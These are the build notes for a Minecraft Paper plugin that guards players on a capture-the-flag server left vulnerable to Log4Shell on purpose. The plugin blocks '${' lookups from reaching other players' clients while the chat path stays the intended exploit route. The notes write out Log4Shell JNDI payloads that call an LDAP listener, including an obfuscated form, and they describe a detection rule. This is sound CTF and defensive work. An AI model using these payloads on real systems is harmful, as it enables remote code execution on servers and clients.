# ChatGuard — build notes

Tiny Paper plugin whose one job is participant safety: the CTF server is
deliberately vulnerable to Log4Shell, but **no payload a player types may ever
reach another player's client** (an unpatched client could otherwise be popped
by the broadcast — the historic Minecraft client-side Log4Shell vector).

Every log4j lookup must contain the literal token `${` (even obfuscated forms
like `${${::-j}ndi:...}`), so one substring check is a complete detector. The
plugin covers every path where a `${` a player controls could be relayed to, and
logged by, someone else's client:

| # | Event | Action | Intended server trigger kept? |
|---|-------|--------|-------------------------------|
| 1 | `AsyncPlayerChatEvent` | keep ONLY the sender as recipient; **not** cancelled | ✅ console still logs the raw line → log4j 2.14.1 still evaluates `${jndi:...}` and the sender's own callback fires |
| 2 | `PlayerCommandPreprocessEvent` | deny-by-default: cancel any command carrying `${`, EXCEPT AuthMe auth commands (login/register/…) whose args never reach other players | trigger stays on chat |
| 3 | `PlayerDeathEvent` | neutralise `${` in the broadcast+logged death line (renamed item/mob) | — |
| 4 | `PrepareAnvilEvent` | neutralise `${` in a result item's display name (the source of #3 and tooltips) | — |
| 5 | `SignChangeEvent` | neutralise `${` in sign lines pushed to nearby clients | — |
| 6 | `PlayerEditBookEvent` | neutralise `${` in written-book title/pages | — |
| 7 | `PlayerJoinEvent` | **not a filter** — sends each joiner an anti-grief disclaimer that `${...}` chat is only shown to themselves. Delivered ~3s after join (scheduler) so it lands below AuthMe's login prompt. Uses `sendRawMessage` (not `sendMessage`) to avoid javac resolving the Spigot bungee `BaseComponent` overload | n/a |

"Neutralise" = insert a zero-width space (`​`) between `$` and `{` so log4j
can never parse it as a lookup, while the text still reads normally. Ordinary
content (no `${`) is left completely untouched, so chat, signs, books, item
names and the social "find 64 diamonds" gimmick all work as usual.

**Only chat (#1) is preserved as a working trigger** — that is the intended
solve path. All other paths are blocked/neutralised because they are not part of
the intended chain; the server-side RCE is unaffected.

The compiled `../plugins/ChatGuard.jar` is checked in and baked into the image
by `mc-box/Dockerfile` (same pattern as `AuthMe.jar`). Rebuild only if you edit
the source.

## Rebuild

Compile against the Paper 1.18 API (+ adventure + examination, pulled in
transitively by `BookMeta`), targeting Java 17. Use a **JDK 17 or 21** `javac`
with `--release 17` — **not** JDK 26 (its `javac` crashed on `--release 17`
here; JDK 21 works).

```sh
cd mc-box/plugins-src/chatguard

# 1. Fetch the compile-time API jars (network needed once):
curl -o /tmp/paper-api.jar \
  "https://repo.papermc.io/repository/maven-public/io/papermc/paper/paper-api/1.18-R0.1-SNAPSHOT/paper-api-1.18-R0.1-20211210.020702-61.jar"
curl -o /tmp/adventure-api.jar \
  "https://repo1.maven.org/maven2/net/kyori/adventure-api/4.9.3/adventure-api-4.9.3.jar"
curl -o /tmp/examination-api.jar \
  "https://repo1.maven.org/maven2/net/kyori/examination-api/1.3.0/examination-api-1.3.0.jar"

# 2. Compile + jar (Java 17 bytecode), e.g. with the JDK 21 toolchain:
rm -rf out && mkdir out
/usr/lib/jvm/java-21-openjdk/bin/javac --release 17 \
  -cp "/tmp/paper-api.jar:/tmp/adventure-api.jar:/tmp/examination-api.jar" \
  -d out purplecraft/chatguard/ChatGuard.java
cp plugin.yml out/
( cd out && jar --create --file ../../../plugins/ChatGuard.jar \
    plugin.yml purplecraft/chatguard/ChatGuard.class )
```

(Deprecation notes on `getDeathMessage`/`setDisplayName` String APIs are
expected and harmless.)

Then `docker compose build mc-box` (or `docker compose up -d --build mc-box`).

## Verify in-game (important)
Join with two accounts, stand next to each other, and confirm **account B never
sees the literal payload** while **account A's LDAP listener still gets the
callback** for each path:

1. Normal chat `hi` → B sees it (social aspect intact).
2. Chat `${jndi:ldap://<A-ip>:1389/x}` → B sees nothing; A's callback fires.
3. `/me ${jndi:...}` and `/msg B ${jndi:...}` → cancelled; B sees nothing.
4. Anvil-rename an item to `${jndi:...}`, kill B with it → death line shows the
   broken `$​{...}`, no lookup.
5. Sign / book containing `${jndi:...}` → rendered broken, no lookup.

If the chat callback ever stops firing on some Paper build, switch handler #1 to
`event.setCancelled(true)` + a direct `org.apache.logging.log4j.LogManager
.getLogger("chat").info(raw)` (add log4j-api to the compile classpath).
